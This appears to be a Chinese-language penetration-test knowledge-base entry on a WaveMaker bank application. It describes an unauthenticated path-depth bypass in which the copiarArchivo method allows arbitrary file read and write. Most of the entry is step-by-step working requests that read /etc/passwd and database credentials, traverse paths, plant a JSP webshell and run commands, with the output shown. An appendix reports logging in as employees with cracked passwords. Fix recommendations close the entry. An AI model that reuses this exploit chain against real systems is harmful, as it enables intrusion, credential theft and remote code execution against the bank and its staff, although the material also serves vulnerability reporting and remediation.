# WaveMaker bmvapis `copiarArchivo` 未授权任意文件复制（三段路径绕过）→ 任意读写 → JSP 命令执行

## 结论
`/<app>/services/bmvapis.json` 是 WaveMaker 的后端 JSON-RPC 分发器，正常两段路径受 Spring Security 保护；改成三段 `/<app>/services/zz/bmvapis.json` 即无鉴权放行。其 `copiarArchivo(origen,destino)` 直接把参数当绝对路径 `FileInputStream` → `FileOutputStream` 拷贝，**无 canonical path / 前缀 / 白名单校验**，等于匿名拿到「JVM 用户可读即读、JVM 用户可写即写」的原语；同一服务的 `copiarAdjunto` 参数亦可穿越。最终可由「写 JSP 进 exploded webapp → 请求该 JSP」取得命令执行。

## 前置条件
- 能访问应用端口（内网直连；若外部不通，在目标主机上以任一进程身份打 `127.0.0.1:<port>` 同样有效）。
- 无需账号 / Cookie / Token / Session。
- 源文件对 JVM 运行用户（本例 wildfly）可读，目标目录对其可写。
- 判空：`<app>` 是应用上下文（本例 8090 上的 `bmvadmin`，同类应用还有 `bmvcajaahorro`）。

## 请求

### 0) 基线（必须 302，证明服务存在且被保护）
```
POST /<app>/services/bmvapis.json HTTP/1.1
Host: <APP_HOST>:8090
Content-Type: application/json

{"method":"incomePredictor","id":"1","params":["1"]}
```
```
HTTP/1.1 302 Found
Location: http://<APP_HOST>:8090/<app>/login.html;jsessionid=...
```
返回 404 = 上下文/服务名写错；返回 200 = 该实例本来就没鉴权。

### 1) 三段路径绕过（body 一字不改）
```
POST /<app>/services/zz/bmvapis.json HTTP/1.1
Host: <APP_HOST>:8090
Content-Type: application/json

{"method":"incomePredictor","id":"1","params":["1"]}
```
```
HTTP/1.1 200 OK
{"error":"Exception: java.io.FileNotFoundException: http://<CORE_BANK_HOST>:8090/MasVentasApis/restservices/IncomePredictor"}
```
注意：这里 200 + error 也算成功——说明方法已执行并真实访问了下游内网地址。

### 2) 任意复制 / 任意读（实证必须读回）
```
POST /<app>/services/zz/bmvapis.json HTTP/1.1
Content-Type: application/json

{"method":"copiarArchivo","id":"1","params":["<SRC>","<DST>"]}
```
```
HTTP/1.1 200 OK
{"result":true}
```
`{"result":true}` 只代表方法返回，**必须在可读侧核对**：`md5sum <SRC> <DST>` 一致，或内容含预期标记。

实测样本（同环境）：
| 源 | 目标 | 回包 | 校验 |
|---|---|---|---|
| `/etc/passwd` | `/tmp/<rand>/passwd.txt` | `{"result":true}` | md5 与源一致，`root:x:0:0:` |
| `<webapp>/WEB-INF/classes/hiberDB.properties` | `/tmp/<rand>/db.properties` | `{"result":true}` | md5 双向一致；含 `jdbc:postgresql://<DB_HOST>:5432/<db>`、`username=<u>`、`password=<REDACTED>` |

用途：读部署配置（DB 连接串、固定密钥）、读其他应用上下文里的源码/密钥、把已有 WebShell 搬到可执行目录。

### 3) 同服务写原语（参数穿越）
```
{"method":"copiarAdjunto","id":"1","params":["../../../../tmp/<rand>/dir","zz1","../../Readme.txt"]}
```
返回 `{"result":true}`，文件实际落在应用目录之外（实测 `/tmp/Readme.txt`，249B）。
判据：在应用目录之外的路径确认文件出现且内容一致。

### 4) 升级为命令执行（写 JSP 进运行中的 webapp）
1. 先取得一份 JSP 命令马（可用上面任意读从別处复制，或由 `copiarArchivo` 从已有文件搬入）。
2. 找到运行中部署的 exploded docBase（形如 `/opt/wildfly/standalone/.../content-<hash>/`，即应用根；也可从 `jboss-web.xml`/部署目录推断）。
3. 复制进两个应用根：
```
{"method":"copiarArchivo","id":"1","params":["/tmp/<rand>/zz.jsp","<docBase>/zz<rand>.jsp"]}
```
两次均 `{"result":true}`（本例两处 JSP md5 一致）。
4. 请求验证：
```
GET /<app>/zz<rand>.jsp?cmd=id
```
```
uid=998(wildfly) gid=998(wildfly) groups=998(wildfly)
```
有公网反代时同一 URL 走 `https://<PUBLIC_WEB>/<module>/zz<rand>.jsp?cmd=id` 也返回 200 与命令输出（实测）。
5. 持久化候选（**未成立，仅推断**）：把 WAR 复制到 `.../standalone/deployments/`，实测 9s 内未生成 `.deployed`、新上下文 404 —— 需重启才生效，不要当即时 RCE。

## 根因
- `WEB-INF/project-security.xml`（只读核对）：
```
<intercept-url pattern="/securityservice.json" access="permitAll"/>
<intercept-url pattern="/*.json"     access="isAuthenticated()"/>
<intercept-url pattern="/*/*.json"   access="isAuthenticated()"/>
```
只有 1~2 段 `.json` 被管；3 段无匹配规则 → 默认放行。
- `com.wavemaker.runtime.server.ServerUtils#getServiceName()` 取 requestURI 末段、忽略多余段；`web.xml` 中 `JSONRPCController` 映射 `*.json` → 任意深度都能进控制器。
- `bmvapis.class`（`javap -p -c -constants`）：`copiarArchivo` 直接 `new FileInputStream(new File(p1))` → `new FileOutputStream(new File(p2))`，无 `getCanonicalPath`/前缀/白名单检查；`copiarAdjunto` 的 `cuit`/`fileName` 拼接同样未 normalize。

## 边界与常见误判
| 现象 | 含义 |
|---|---|
| 两段 404 | 上下文/服务名错，或 servlet-mapping 非 `*.json` |
| 三段后 302/403 | 已修补（`/services/**` 或按 servletPath 校验的 filter） |
| 三段成功但复制返回 error | 源不可读/目标不可写（JVM 用户权限边界）；不是绕过失败 |
| `{"result":true}` 但目标文件不存在 | 路径写错或跨挂载点；必须读回校验 |
| JSP 落到静态目录（如 `/bankeo/...`）返回源码 + `application/octet-stream` | 该目录由静态处理器服务，不编译 JSP；换 exploded webapp 根（参见 KB 545） |
| 只写了 `standalone/deployments/*.war` 就断言 RCE | 未热部署，需重启；属持久化候选 |
| 外部直连 8090 超时 | 该端口仅内网/本机可达，用目标机进程身份打环回，不要判死 |

## 关联条目
- `wavemaker-jsonrpc-service-path-depth-bypass-spring-security`（kb 851）：同一条三段路径绕过，讲清 Spring Security 规则；本条是挂在它上面的文件读写原语。
- `wildfly-undertow-bankeo-static-write-jsp-no-exec`（kb 545，negative）：静态目录写 JSP 不执行的判据，与本条的 webapp 根形成对照。
- `postgres-app-users-unsalted-sha256-hash-offline-crack`（kb 520）：本环境 DB 口令表的离线还原，是「拿到配置文件 → 横向」的下一步。

## 附：同批出现的账号面结论（相关但不在本条主线，口令均已脱敏）
- 用 DB 中离线还原的员工口令逐个登录 `/<app>/j_spring_security_check`（每账号 1 次）：12 个账号全部 302 + JSESSIONID，`securityService.json {"method":"getUserName"}` 回显同名、`isAuthenticated` 为 true。
- Spring 认证查询把 `enabled` 写死为 1，`activo=false` / `fechabaja` 早于 2021 年的账号仍可登录（离职账号未失效）。
- 服务端不按角色鉴权：`Usuarios`、`BlanqueoClave`、`CajaAhorroValidar` 等页面资产对低权账号一律 200 下发，权限只体现在客户端菜单；高权角色可实际执行员工口令重置与开户审批（`bmvapis.altaCajaAhorro`）。
- 复现要点：口令来源见 kb 520；默认账号名可从 DB `usuarios` 表导出，不要在正文/日志里落明文口令。

## 修复建议
1. Spring Security 对 `/services/**` 全量鉴权，且按规范化后的 servletPath 匹配（不要按原始 requestURI 段数）。
2. `copiarArchivo`/`copiarAdjunto` 增加 `getCanonicalPath()` 前缀白名单，禁止绝对路径与 `..`。
3. 部署目录/临时 docBase 收权到独立用户，禁用或隔离 JSP，管理端口限管理网。
4. 轮换已泄露的配置与 DB 凭据；修复认证查询中的 `enabled` 硬编码与停用账号判定。